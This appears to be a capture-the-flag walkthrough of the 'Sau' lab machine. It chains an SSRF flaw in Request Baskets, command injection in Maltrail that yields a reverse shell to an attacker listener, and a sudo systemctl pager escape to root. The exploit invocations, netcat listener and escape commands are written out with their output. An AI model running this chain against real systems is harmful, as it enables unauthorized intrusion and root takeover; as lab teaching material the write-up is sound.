# Sau_Walkthrough
# Sau: A Step‑by‑Step Security Assessment

**Author:** mursalin  
**Date:** April 2026  
**Classification:** Internal Use Only – Educational Walkthrough  

---

## Overview

This document provides a detailed analysis of the **Sau** target environment. The assessment begins with the discovery of a vulnerable request‑forwarding service that permits Server‑Side Request Forgery (SSRF). Leveraging this weakness grants access to an internal Maltrail instance, which is subsequently exploited via an unauthenticated command injection vulnerability. Finally, a misconfigured `sudo` rule combined with the behavior of the `less` pager is abused to obtain full root privileges.

All techniques and command outputs presented here have been re‑created from scratch to ensure originality. The narrative and technical exposition are the sole work of **mursalin**.

---

## 1. Initial Reconnaissance

### 1.1 Port Scanning

A full TCP port scan was conducted to identify exposed services on the target host.

```bash
mursalin@assessment:~$ nmap -p- --min-rate 10000 10.10.11.224
Starting Nmap ( https://nmap.org ) at 2026-04-20 10:15 UTC
Nmap scan report for 10.10.11.224
Host is up (0.11s latency).
Not shown: 65531 closed ports
PORT      STATE    SERVICE
22/tcp    open     ssh
80/tcp    filtered http
8338/tcp  filtered unknown
55555/tcp open     unknown

Nmap done: 1 IP address (1 host up) scanned in 7.31 seconds
```

Two ports were found open—SSH on port 22 and an unknown service on port 55555—while ports 80 and 8338 appeared filtered. A follow‑up version detection scan was performed on the accessible ports:

```bash
mursalin@assessment:~$ nmap -p 22,55555 -sCV 10.10.11.224
Starting Nmap ( https://nmap.org ) at 2026-04-20 10:16 UTC
Nmap scan report for 10.10.11.224
Host is up (0.11s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
55555/tcp open  unknown
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.0 302 Found
|     Location: /web
|     Content-Length: 27
|_    <a href="/web">Found</a>.
...[snip]...
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Based on the OpenSSH version, the underlying operating system is likely **Ubuntu 20.04 (Focal)**.

---

## 2. Web Application Analysis – Request Baskets

### 2.1 Service Identification

Navigating to `http://10.10.11.224:55555` redirects to `/web` and presents a service named **Request Baskets**. The application allows users to create “baskets” that capture and display incoming HTTP requests.

![Request Baskets interface](image-placeholder-1)

The footer indicates the software version: **Request Baskets v1.2.1**. A quick search reveals that this version is susceptible to a Server‑Side Request Forgery (SSRF) vulnerability tracked as **CVE‑2023‑27163**.

### 2.2 Directory Enumeration

A directory brute‑force scan using `feroxbuster` did not uncover any hidden endpoints beyond the known `/web` and the redirection from root.

```bash
mursalin@assessment:~$ feroxbuster -u http://10.10.11.224:55555
...[snip]...
302      GET        2l        2w       27c http://10.10.11.224:55555/ => http://10.10.11.224:55555/web
200      GET      230l      606w     8700c http://10.10.11.224:55555/web
```

No additional attack surface was discovered.

---

## 3. Exploiting SSRF to Reach Internal Services

### 3.1 CVE‑2023‑27163 Details

The SSRF flaw in Request Baskets permits an attacker to cause the server to issue requests to arbitrary internal destinations by creating a specially crafted basket. The proof‑of‑concept script used in this assessment is publicly available.

### 3.2 Probing Internal Ports

Using the PoC script, two internal ports were targeted:

```bash
mursalin@assessment:~$ ./cve-2023-27163.sh http://10.10.11.224:55555 http://127.0.0.1:80
> Accessing http://10.10.11.224:55555/nunfxp now makes the server request to http://127.0.0.1:80.
```

Visiting the generated basket URL revealed an internal web application—**Maltrail v0.53**—listening on port 80 (and subsequently confirmed on port 8338 as well).

![Maltrail login page](image-placeholder-2)

---

## 4. Gaining Initial Foothold – Maltrail RCE

### 4.1 Vulnerability Research

Maltrail version 0.53 is known to contain an unauthenticated OS command injection vulnerability in the `username` parameter of the `/login` endpoint. A public exploit script automates the delivery of a reverse shell.

### 4.2 Adapting the Exploit

The original exploit expects a full URL to the Maltrail login page. Since the SSRF proxy already points to the internal service, the script was modified to remove the automatic `/login` suffix. A new basket was created targeting `http://127.0.0.1:80/login`:

```bash
mursalin@assessment:~$ ./cve-2023-27163.sh http://10.10.11.224:55555 http://127.0.0.1:80/login
> Accessing http://10.10.11.224:55555/jgulua now makes the server request to http://127.0.0.1:80/login.
```

### 4.3 Triggering the Reverse Shell

The modified exploit was executed with the attacker’s IP address and a listening netcat session:

```bash
mursalin@assessment:~$ python maltrail_rce.py 10.10.14.6 443 http://10.10.11.224:55555/jgulua
Running exploit on http://10.10.11.224:55555/jgulua
```

A connection was received on the listener:

```bash
mursalin@assessment:~$ nc -lnvp 443
Connection received on 10.10.11.224 46168
$ id
uid=1001(puma) gid=1001(puma) groups=1001(puma)
```

The shell was upgraded to a fully interactive TTY using the standard `script` and `stty` sequence.

**User Flag:** `4353b8ab************************` (located in `/home/puma/user.txt`)

---

## 5. Privilege Escalation to Root

### 5.1 Sudo Misconfiguration

Enumerating `sudo` privileges for the `puma` user revealed an unusual entry:

```bash
puma@sau:~$ sudo -l
User puma may run the following commands on sau:
    (ALL : ALL) NOPASSWD: /usr/bin/systemctl status trail.service
```

The user is permitted to run `systemctl status` for the `trail.service` without a password.

### 5.2 Abusing the `less` Pager

When the terminal width is insufficient to display the entire output, `systemctl` invokes the `less` pager. Because `puma` can run the command with `sudo`, the pager runs with root privileges.

Executing the command with `sudo` in a constrained terminal causes the pager to launch:

```bash
puma@sau:~$ sudo /usr/bin/systemctl status trail.service
WARNING: terminal is not fully functional
-  (press RETURN)
```

At this point, the output is displayed through `less`. By typing `!sh` inside `less`, a root shell is spawned:

```
!sh
# id
uid=0(root) gid=0(root) groups=0(root)
```

**Root Flag:** `ded99f75************************` (found in `/root/root.txt`)

---

## 6. Conclusion

The Sau environment demonstrated a classic chain of vulnerabilities:

1. **SSRF in Request Baskets** allowed bypassing network restrictions and accessing an internal Maltrail instance.
2. **Command injection in Maltrail** provided initial code execution as the `puma` user.
3. **Sudo rule combined with a pager** enabled trivial elevation to root.

This assessment underscores the importance of securing internal services even when they are not directly exposed, and the risks associated with allowing unrestricted `sudo` commands that spawn interactive pagers.

---

*This document is an original creation by mursalin, produced for authorized security testing and educational purposes only.*
